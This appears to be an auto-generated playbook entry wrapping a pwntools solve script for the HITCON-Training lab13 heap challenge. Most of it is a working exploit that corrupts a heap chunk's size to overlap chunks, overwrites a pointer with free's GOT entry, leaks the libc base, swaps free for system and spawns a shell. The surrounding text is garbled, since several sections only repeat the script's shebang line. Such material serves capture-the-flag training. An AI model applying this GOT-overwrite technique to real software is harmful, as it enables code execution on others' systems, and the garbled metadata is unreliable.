# lab13

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9A57B9EF44FE6D26`
> Repository: bash-c/HITCON-Training-Writeup
> Original path: LAB/lab13/solve.py
> Source: https://github.com/bash-c/HITCON-Training-Writeup/blob/8a3e329d2f8a5ad1e0947a80bdde90d79e71d873/LAB/lab13/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*-

## Concept

!/usr/bin/env python -*- coding: utf-8 -*-

## Objective

Use the documented lab13 script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- lab13
- miscellaneous
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*-

**Expected:** The script's inputs and assumptions match the target.

### exploitation: lab13

Run the documented lab13 script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
__Auther__ = 'M4x'

from pwn import *
context.log_level = "debug"

def create(size, content):
    io.sendlineafter(" :", "1")
    io.sendlineafter(" : ", str(size))
    io.sendlineafter(":", content)

def edit(idx, content):
    io.sendlineafter(" :", "2")
    io.sendlineafter(" :", str(idx))
    io.sendlineafter(" : ", content)

def show(idx):
    io.sendlineafter(" :", "3")
    io.sendlineafter(" :", str(idx))

def delete(idx):
    io.sendlineafter(" :", "4")
    io.sendlineafter(" :", str(idx))

if __name__ == "__main__":
    io = process("./heapcreator", {"LD_LOADPRE": "/lib/x86_64-linux-gnu/libc.so.6"})
    libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")

    create(0x18, '0000') # 0
    create(0x10, '1111') # 1

    payload = "/bin/sh\0" + cyclic(0x10) + p8(0x41)
    edit(0, payload) # overwrite 1

    delete(1) # overlapping chunk

    freeGot = 0x0000000000602018
    payload = p64(0) * 4 + p64(0x30) + p64(freeGot)
    create(0x30, payload)
    show(1)

    libcBase = u64(io.recvuntil("\x7f")[-6: ].ljust(8, "\x00")) - libc.sym["free"]
    success("libcBase -> {:#x}".format(libcBase))
    #  pause()
    edit(1, p64(libcBase + libc.sym["system"]))

    delete(0)
    io.interactive()
    io.close()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `bash-c/HITCON-Training-Writeup`
- Path: `LAB/lab13/solve.py`
- Commit: `8a3e329d2f8a5ad1e0947a80bdde90d79e71d873`
- URL: https://github.com/bash-c/HITCON-Training-Writeup/blob/8a3e329d2f8a5ad1e0947a80bdde90d79e71d873/LAB/lab13/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
